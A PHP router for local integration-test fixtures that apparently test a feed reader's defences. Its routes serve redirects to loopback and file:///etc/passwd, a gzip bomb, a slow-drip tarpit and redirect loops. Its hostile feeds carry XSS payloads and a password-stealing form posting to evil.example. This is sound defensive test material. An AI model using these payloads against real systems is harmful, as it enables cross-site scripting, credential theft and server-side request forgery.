<?php
// Deterministic local fixture server for integration tests (PHP built-in server).
// Run: php -S 127.0.0.1:8082 -t tests/fixtures tests/fixtures/router.php
// Serves only the routes below; nothing is fetched from the internet.

$path = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);

switch ($path) {
    case '/article.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/article.html');
        return true;

    case '/escaped.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/escaped.html');
        return true;

    case '/jsonld.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/jsonld.html');
        return true;

    case '/jsonld-feed.xml':
        // First item has JSON-LD (author, date); second has none. Used to check nothing carries over.
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>LD</title><link>' . $base . '/</link><description>d</description>'
            . '<item><title>Feed title one</title><link>' . $base . '/jsonld.html</link><guid>ld1</guid><description>short</description></item>'
            . '<item><title>Feed title two</title><link>' . $base . '/features.html</link><guid>ld2</guid><description>short</description></item>'
            . '</channel></rss>';
        return true;

    case '/features.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/features.html');
        return true;

    case '/feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        readfile(__DIR__ . '/feed.xml');
        return true;

    case '/nasty.html':
        header('Content-Type: text/html; charset=utf-8');
        readfile(__DIR__ . '/nasty.html');
        return true;

    case '/nasty-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        readfile(__DIR__ . '/nasty-feed.xml');
        return true;

    case '/gone.html':
        http_response_code(404);
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><body>gone</body></html>';
        return true;

    case '/identifier-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        readfile(__DIR__ . '/identifier-feed.xml');
        return true;

    case '/big.bin':
        // 20 MiB body: must be cut off by the response size cap.
        header('Content-Type: text/html; charset=utf-8');
        $chunk = str_repeat('A', 1048576);
        for ($i = 0; $i < 20; $i++) {
            echo $chunk;
            flush();
        }
        return true;

    case '/redirect-internal':
        // Redirects to a loopback address that is not on the test allow-list.
        header('Location: http://127.0.0.1:9/secret', true, 302);
        return true;

    case '/redirect-file':
        header('Location: file:///etc/passwd', true, 302);
        return true;

    case '/redirect-ok':
        header('Location: /article.html', true, 301);
        return true;

    case '/redirect-utm':
        header('Location: /article.html?utm_source=rss&id=42', true, 302);
        return true;

    case '/gzip-meta-refresh.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode('<html><head><meta http-equiv="refresh" content="0; url=/article.html"></head><body>wait</body></html>', 6);
        return true;

    case '/echo-accept-encoding.html':
        header('Content-Type: text/html; charset=utf-8');
        $ae = $_SERVER['HTTP_ACCEPT_ENCODING'] ?? '';
        echo '<html><body><p>AE=' . htmlspecialchars($ae, ENT_QUOTES, 'UTF-8') . '</p></body></html>';
        return true;

    case '/gzip-empty.pdf':
        header('Content-Type: application/pdf');
        header('Content-Encoding: gzip');
        return true;

    case '/single-page-host.html':
        $target = isset($_GET['to']) ? (string)$_GET['to'] : '/article.html';
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Original Page</title></head><body>'
            . '<a class="print" href="' . htmlspecialchars($target, ENT_QUOTES, 'UTF-8') . '">Print</a>'
            . '<article><p>Original page body paragraph with enough words and commas, sentences, and safe prose to be extracted cleanly by readability heuristics.</p>'
            . '<p>Second original paragraph, also long enough, with more words, more commas, and more content so scoring selects this container cleanly.</p>'
            . '<p>Third original paragraph with additional prose, punctuation, and details to comfortably exceed the extraction minimum threshold.</p></article>'
            . '</body></html>';
        return true;

    case '/relative-http-query.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Query Link</title></head><body>'
            . '<article><p>Article paragraph with a relative link whose query string contains an absolute URL and enough prose, commas, and sentences for readability.</p>'
            . '<p>Second paragraph with <a href="/go?next=http://other.example/x">relative redirect link</a> and enough words, commas, and sentences for scoring.</p>'
            . '<p>Third paragraph adding more ordinary prose, commas, and structure so the article container always exceeds readability thresholds.</p>'
            . '</article></body></html>';
        return true;

    case '/redirect-loop':
        $hop = isset($_GET['h']) ? ((int)$_GET['h'] + 1) : 1;
        header('Location: /redirect-loop?h=' . $hop, true, 302);
        return true;

    case '/slow':
        // Holds the connection longer than the fetch timeout used by the tests.
        sleep(5);
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><body>slow</body></html>';
        return true;

    case '/broken-feed.xml':
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<rss><channel><title>Unclosed';
        return true;

    case '/binary.pdf':
        header('Content-Type: application/pdf');
        echo '%PDF-1.4 fixture';
        return true;

    case '/gzip-ok.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode(file_get_contents(__DIR__ . '/article.html'), 6);
        return true;

    case '/gzip-bomb.html':
        // ~15 KiB compressed expanding to 15 MiB (> 10 MiB MAX_RESPONSE_BYTES cap).
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo gzencode(str_repeat('A', 15 * 1024 * 1024), 9);
        return true;

    case '/gzip-corrupt.html':
        header('Content-Type: text/html; charset=utf-8');
        header('Content-Encoding: gzip');
        echo "not-valid-gzip-stream";
        return true;

    case '/meta-refresh-internal.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><head><meta http-equiv="refresh" content="0; url=http://127.0.0.1:9/pwn"></head><body>redirect</body></html>';
        return true;

    case '/meta-refresh-file.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<html><head><meta http-equiv="refresh" content="0; url=file:///etc/passwd"></head><body>redirect</body></html>';
        return true;

    case '/hostile-article.html':
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>&lt;img src=x onerror=alert(4)&gt;Hostile Extracted Title</title></head><body>'
            . '<article><h1 class="instapaper_title">&lt;img src=x onerror=alert(4)&gt;Hostile Extracted Title</h1>'
            . '<p>First paragraph of a long enough article body to be extracted by readability heuristics, with commas, sentences, and safe prose.</p>'
            . '<p>Second paragraph, also long enough, with more words, more commas, and more content so scoring selects this article cleanly.</p>'
            . '<p><a href="javascript:alert(5)">bad link</a> and <a href="/article.html">good link</a></p>'
            . '</article></body></html>';
        return true;

    case '/hostile-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title>Feed &lt;script&gt;alert(1)&lt;/script&gt; Title</title>'
            . '<link>javascript:alert(1)</link>'
            . '<description>Channel &lt;b&gt;desc&lt;/b&gt;</description>'
            . '<item>'
            . '<title>&lt;img src=x onerror=alert(2)&gt;JsLink Item</title>'
            . '<link>javascript:alert(2)</link>'
            . '<description>Fallback body with &lt;script&gt;alert(3)&lt;/script&gt; text.</description>'
            . '</item>'
            . '<item>'
            . '<title>Feed Item Two</title>'
            . '<link>' . $base . '/hostile-article.html</link>'
            . '<guid>h2</guid>'
            . '<description>short</description>'
            . '</item>'
            . '</channel></rss>';
        return true;

    case '/untitled-fail-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title></title>'
            . '<link></link>'
            . '<description></description>'
            . '<item>'
            . '<title></title>'
            . '<link>' . $base . '/gone.html</link>'
            . '<guid>u1</guid>'
            . '<description></description>'
            . '</item>'
            . '</channel></rss>';
        return true;

    case '/page-loop':
        $p = isset($_GET['p']) ? max(1, (int)$_GET['p']) : 1;
        $next = ($p < 40) ? ('/page-loop?p=' . ($p + 1)) : '/page-loop?p=1';
        header('Content-Type: text/html; charset=utf-8');
        echo '<!DOCTYPE html><html lang="en"><head><title>Paged Article</title></head><body>'
            . '<article><h1>Paged Article</h1>'
            . '<p>PageMarker-' . $p . ': first paragraph of a long enough article body to be extracted by readability heuristics, with commas, sentences, and enough words.</p>'
            . '<p>Second paragraph on page ' . $p . ', also long enough, with more words, more commas, and more content so scoring prefers this container.</p>'
            . '</article>'
            . '<div class="pagination"><a rel="next" href="' . htmlspecialchars($next, ENT_QUOTES, 'UTF-8') . '">Next page</a></div>'
            . '</body></html>';
        return true;

    case '/many-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        echo '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Many</title><link>' . $base . '/</link><description>Many items</description>';
        for ($i = 1; $i <= 40; $i++) {
            echo '<item><title>Item ' . $i . '</title><link>' . $base . '/article.html?i=' . $i . '</link><guid>m' . $i . '</guid><description>d</description></item>';
        }
        echo '</channel></rss>';
        return true;

    case '/drip':
        // Slow-drip tarpit: emits 1 byte every 0.35s so low-speed transfer guards must abort it quickly.
        header('Content-Type: text/html; charset=utf-8');
        for ($i = 0; $i < 30; $i++) {
            echo 'a';
            flush();
            usleep(350000);
        }
        return true;

    case '/echo-headers.html':
        header('Content-Type: text/html; charset=utf-8');
        $ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
        $ref = $_SERVER['HTTP_REFERER'] ?? '';
        $inj = $_SERVER['HTTP_X_INJECTED'] ?? '';
        echo '<html><body><p>UA=' . htmlspecialchars($ua, ENT_QUOTES, 'UTF-8')
            . ' REF=' . htmlspecialchars($ref, ENT_QUOTES, 'UTF-8')
            . ' XINJ=' . htmlspecialchars($inj, ENT_QUOTES, 'UTF-8')
            . '</p></body></html>';
        return true;

    case '/fallback-nasty-feed.xml':
        $port = $_SERVER['SERVER_PORT'] ?? 8082;
        $base = "http://127.0.0.1:$port";
        header('Content-Type: application/rss+xml; charset=utf-8');
        $desc = '<p>Safe fallback text</p>'
            . '<style>body{display:none}</style>'
            . '<link rel="stylesheet" href="https://evil.example/x.css">'
            . '<form action="https://evil.example/steal"><input type="password" name="pw"><button>Go</button></form>'
            . '<meta http-equiv="refresh" content="0;url=https://evil.example">'
            . '<template><img src="https://evil.example/t.png" onerror="alert(1)"></template>'
            . '<a href="file:///etc/passwd">badfile</a>'
            . '<img src="file:///etc/passwd" alt="badimg">'
            . '<a href="mailto:hi@example.com">mail</a>'
            . '<img src="https://ok.example/a.jpg" srcset="javascript:alert(9) 1x, file:///etc/passwd 2x, https://ok.example/a-2x.jpg 2x" alt="ok">';
        echo '<?xml version="1.0" encoding="UTF-8"?>'
            . '<rss version="2.0"><channel>'
            . '<title>Fallback Nasty</title><link>' . $base . '/</link><description>d</description>'
            . '<item><title>Fallback Item</title><link>' . $base . '/gone.html</link><guid>fn1</guid>'
            . '<description>' . htmlspecialchars($desc, ENT_XML1 | ENT_QUOTES, 'UTF-8') . '</description>'
            . '</item></channel></rss>';
        return true;

    default:
        http_response_code(404);
        echo 'not found';
        return true;
}
